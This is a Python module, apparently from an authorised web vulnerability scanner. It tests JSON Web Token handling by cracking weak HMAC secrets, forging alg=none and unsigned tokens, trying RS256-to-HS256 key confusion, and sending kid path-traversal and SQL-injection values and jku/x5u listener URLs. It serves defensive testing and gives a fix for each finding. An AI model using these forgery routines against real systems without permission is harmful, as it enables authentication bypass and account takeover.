"""JSON Web Token checks: unsigned, unverified, weakly signed, confused and expired tokens."""

from __future__ import annotations

import base64
import binascii
import hashlib
import hmac
import json
import re
import time
from dataclasses import dataclass
from pathlib import Path
from typing import Any
from urllib.parse import urljoin

from .. import payloads as payload_lib
from ..http import Response
from ..models import Finding
from .base import Check, ScanContext, register
from .oob import listener_for
from .scan_utils import full_url

_TOKEN = re.compile(r"\beyJ[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]*")
_DIGESTS = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}
_WORDS = Path(__file__).with_name("data") / "jwt_secrets.txt"
FORGE_VECTOR = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N"


def b64d(part: str) -> bytes:
    return base64.urlsafe_b64decode((part + "=" * (-len(part) % 4)).encode())


def b64e(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


@dataclass(frozen=True)
class Token:
    raw: str
    header: dict[str, Any]
    payload: dict[str, Any]
    signature: str
    carrier: str = "Authorization"  # header name, or "cookie:NAME"
    prefix: str = "Bearer "

    def headers(self, raw: str) -> dict[str, str]:
        if self.carrier.startswith("cookie:"):
            return {"Cookie": f"{self.carrier[7:]}={raw}"}
        return {self.carrier: f"{self.prefix}{raw}"}


def parse_token(raw: str, carrier: str = "Authorization", prefix: str = "Bearer ") -> Token | None:
    parts = raw.split(".")
    if len(parts) != 3:
        return None
    try:
        header, payload = json.loads(b64d(parts[0])), json.loads(b64d(parts[1]))
    except (ValueError, binascii.Error):
        return None
    if not isinstance(header, dict) or not isinstance(payload, dict):
        return None
    return Token(raw, header, payload, parts[2], carrier, prefix)


def forge(header: dict[str, Any], payload: dict[str, Any], key: bytes | None = None) -> str:
    """A token signed with ``key`` (HMAC), or unsigned when ``key`` is None."""
    body = f"{b64e(json.dumps(header).encode())}.{b64e(json.dumps(payload).encode())}"
    digest = _DIGESTS.get(str(header.get("alg")))
    if key is None or digest is None:
        return body + "."
    return f"{body}.{b64e(hmac.new(key, body.encode(), digest).digest())}"


def candidate_secrets(ctx: ScanContext) -> list[str]:
    words = payload_lib.get_payloads("jwt.weak_secrets") + _WORDS.read_text(encoding="utf-8").split("\n")
    host = re.sub(r"^https?://|[:/].*$", "", ctx.base_url)
    names = {host, *host.split("."), ctx.guard.policy.engagement}
    words += [f"{n}{suffix}" for n in names if n for suffix in ("", "secret", "_secret", "-secret", "123", "key", "jwt")]
    return list(dict.fromkeys(w for w in words if not w.startswith("#"))) + [""]


def crack(token: Token, secrets: list[str]) -> str | None:
    digest = _DIGESTS.get(str(token.header.get("alg", "")).upper())
    if not digest:
        return None
    signed = token.raw.rsplit(".", 1)[0].encode()
    try:
        signature = b64d(token.signature)
    except (ValueError, binascii.Error):
        return None
    return next((s for s in secrets if hmac.compare_digest(hmac.new(s.encode(), signed, digest).digest(), signature)), None)


def _der(tag: int, content: bytes) -> bytes:
    size = len(content)
    if size < 128:
        length = bytes([size])
    else:
        packed = size.to_bytes((size.bit_length() + 7) // 8, "big")
        length = bytes([0x80 | len(packed)]) + packed
    return bytes([tag]) + length + content


def public_key_pem(modulus: bytes, exponent: bytes) -> str:
    """The RSA public key of a JWKS entry in PEM form."""
    integer = lambda raw: _der(2, (b"\0" if raw[0] & 0x80 else b"") + raw)  # noqa: E731
    key = _der(0x30, integer(modulus.lstrip(b"\0")) + integer(exponent.lstrip(b"\0")))
    rsa = bytes.fromhex("300d06092a864886f70d0101010500")
    text = base64.b64encode(_der(0x30, rsa + _der(3, b"\0" + key))).decode()
    return "-----BEGIN PUBLIC KEY-----\n" + "\n".join(text[i : i + 64] for i in range(0, len(text), 64)) + "\n-----END PUBLIC KEY-----\n"


@register
class JwtCheck(Check):
    name = "jwt"
    bug_class = "auth.jwt"
    risk = "active"
    description = "JWT: unsigned, unverified, expired and guessable tokens, algorithm confusion, and key ids that point to files or foreign servers"

    def run(self, ctx: ScanContext) -> list[Finding]:
        findings: dict[tuple[str, str], Finding] = {}
        secrets = candidate_secrets(ctx)
        for token in self._tokens(ctx):
            url = self._protected_url(ctx, token)
            for finding in self._test(ctx, token, url, secrets):
                findings.setdefault((finding.bug_class, finding.url), finding)
        return list(findings.values())

    @staticmethod
    def _tokens(ctx: ScanContext) -> list[Token]:
        found: dict[str, Token] = {}

        def add(raw: str, carrier: str = "Authorization", prefix: str = "Bearer ") -> None:
            token = parse_token(raw, carrier, prefix)
            if token:
                found.setdefault(raw, token)

        for raw in [*ctx.guard.policy.tokens, *((ctx.recipe.get("jwt") or {}).get("tokens") or [])]:
            add(raw)
        for identity in ctx.guard.policy.identities.values():
            for name, value in (identity.get("headers") or {}).items():
                for match in _TOKEN.finditer(str(value)):
                    if name.lower() == "cookie":
                        add(match.group(), "cookie:" + value[: match.start()].rstrip("=").rsplit(";", 1)[-1].strip())
                    else:
                        add(match.group(), name, value[: match.start()])
        for resp in ctx.discovery.responses:
            for match in list(_TOKEN.finditer(resp.body))[:3]:
                add(match.group())
        return list(found.values())[:10]

    @staticmethod
    def _protected_url(ctx: ScanContext, token: Token) -> str:
        """A page that answers with the token and refuses without it."""
        named = (ctx.recipe.get("jwt") or {}).get("protected_url")
        if named:
            return full_url(ctx, named)
        urls = [e.url for e in ctx.discovery.endpoints if e.method == "GET" and (e.secured or e.identity)]
        urls += [u for pages in ctx.discovery.seen_as.values() for u, r in pages.items() if r.ok]
        for url in list(dict.fromkeys(urls))[:15]:
            if ctx.client.get(url).status in (401, 403) and ctx.client.get(url, headers=token.headers(token.raw)).ok:
                return url
        return ""

    def _test(self, ctx: ScanContext, token: Token, url: str, secrets: list[str]) -> list[Finding]:
        out: list[Finding] = []
        alg = str(token.header.get("alg", ""))
        secret = crack(token, secrets)
        if secret is not None:
            out.append(
                self._finding(
                    "auth.jwt_weak_secret", f"JWT signed with {'an empty key' if secret == '' else f'weak secret ({secret!r})'}", "critical" if url else "high", url or ctx.base_url,
                    f"The {alg} signature was made with the guessable key {secret!r}, so anyone can create valid tokens.",
                    "Use a long random secret (>= 32 bytes) per environment and rotate it.", "CWE-521",
                    [{"notes": f"offline check against {len(secrets)} common keys; no request was needed"}],
                )
            )
        if not url:
            if alg.lower() == "none":
                out.append(self._finding("auth.jwt_alg_none", "JWT uses alg=none and has no signature", "high", ctx.base_url, "The token header declares alg=none; set recipe.jwt.protected_url to confirm acceptance.", "Pin the algorithm during verification.", "CWE-347", [], sure=False))
            return out
        if ctx.client.get(url).ok:
            return out  # the page needs no token, so accepting a forged one means nothing

        def accepted(raw: str) -> Response | None:
            resp = ctx.client.get(url, headers=token.headers(raw))
            return resp if 200 <= resp.status < 300 else None

        exp = token.payload.get("exp")
        if isinstance(exp, (int, float)) and exp < time.time():
            resp = accepted(token.raw)
            if resp:
                out.append(self._finding("auth.jwt_expired_accepted", "Expired JWT still accepted", "medium", url, "The supplied JWT has exp in the past; the protected endpoint still returned 200.", "Validate exp/nbf in JWT verification middleware.", "CWE-613", [resp.evidence("expired token accepted")], vector=""))
        fresh = {**token.payload, **({"exp": int(time.time()) + 3600} if exp else {})}
        for name in ("none", "None", "NONE", "nOnE"):
            resp = accepted(forge({**token.header, "alg": name}, fresh))
            if resp:
                out.append(self._finding("auth.jwt_alg_none", "JWT alg=none accepted: authentication bypass", "critical", url, f"A JWT with header alg={name} and an empty signature was accepted by the protected endpoint.", "Pin the accepted algorithm in verification; never accept 'none' or use the token's alg.", "CWE-347", [resp.evidence("forged alg=none token")]))
                break
        body = token.raw.rsplit(".", 1)[0]
        flipped = b64e(hashlib.sha256(token.signature.encode()).digest())
        for label, raw in (("a made-up signature", f"{body}.{flipped}"), ("no signature", f"{body}.")):
            if alg.lower() == "none":
                break
            resp = accepted(raw)
            if resp:
                out.append(self._finding("auth.jwt_signature_not_verified", "JWT signature is not checked", "critical", url, f"The same token with {label} was accepted, so the content can be changed freely.", "Verify the signature of every token before using its content.", "CWE-347", [resp.evidence(f"token with {label}")]))
                break
        out += self._confusion(ctx, token, url, fresh, accepted)
        return out

    def _confusion(self, ctx: ScanContext, token: Token, url: str, payload: dict[str, Any], accepted) -> list[Finding]:  # noqa: ANN001
        out = []
        if str(token.header.get("alg", "")).upper().startswith(("RS", "PS")):
            for path in ("/.well-known/jwks.json", "/jwks.json", "/.well-known/openid-configuration/jwks", "/oauth/jwks", "/api/jwks"):
                doc = ctx.client.get(urljoin(url, path)).json
                keys = [k for k in (doc.get("keys") or [] if isinstance(doc, dict) else []) if isinstance(k, dict) and k.get("n") and k.get("e")]
                for key in keys[:3]:
                    pem = public_key_pem(b64d(key["n"]), b64d(key["e"]))
                    for secret in (pem, pem.strip()):
                        resp = accepted(forge({**token.header, "alg": "HS256"}, payload, secret.encode()))
                        if resp:
                            out.append(self._finding("auth.jwt_algorithm_confusion", "JWT algorithm confusion (RS256 to HS256)", "critical", url, f"A token signed with the public key from {path} as an HMAC secret was accepted.", "Allow only the expected algorithm for each key.", "CWE-347", [resp.evidence("token signed with the public key")]))
                            return out
                if keys:
                    break
        if "kid" in token.header or ctx.deep:
            for kid, key in (("../../../../../../../../dev/null", b""), ("../../../../../../../../proc/sys/kernel/randomize_va_space", b"2\n"), ("x' UNION SELECT 'ombh", b"ombh")):
                resp = accepted(forge({**token.header, "alg": "HS256", "kid": kid}, payload, key))
                if resp:
                    out.append(self._finding("auth.jwt_kid_injection", "JWT key id is used unsafely", "critical", url, f"A token whose 'kid' was {kid!r}, signed with a key known to the attacker, was accepted.", "Look up 'kid' in a fixed list of keys; never use it as a path or in a query.", "CWE-347", [resp.evidence(f"kid: {kid}")]))
                    break
        listener = listener_for(ctx)
        if listener and ("jku" in token.header or "x5u" in token.header or ctx.deep):
            for field in ("jku", "x5u"):
                ticket = listener.ticket(field)
                resp = ctx.client.get(url, headers=token.headers(forge({**token.header, field: ticket.url}, payload, b"x")))
                hits = listener.wait(ticket, 0.5)
                if hits:
                    out.append(self._finding("auth.jwt_key_url", f"JWT '{field}' header makes the server fetch keys from anywhere", "critical", url, f"The server contacted the address in '{field}': {hits[0]}. An attacker can host their own keys and sign any token.", "Ignore jku/x5u or allow only your own key address.", "CWE-347", [resp.evidence(f"{field} pointing to the listener"), {"notes": hits[0]}]))
        return out

    @staticmethod
    def _finding(bug_class: str, title: str, severity: str, url: str, description: str, fix: str, cwe: str, evidence: list, *, sure: bool = True, vector: str = FORGE_VECTOR) -> Finding:
        return Finding(
            title=title,
            bug_class=bug_class,
            severity=severity,
            url=url,
            method="GET",
            parameter="Authorization",
            confidence="confirmed" if sure else "likely",
            description=description,
            impact="Anyone can forge tokens for any user, including admins." if vector else "Revoked or expired sessions remain valid indefinitely.",
            remediation=fix,
            cwe=cwe,
            cvss_vector=vector if sure else "",
            evidence=evidence,
            tags=["jwt", "auth"],
        )
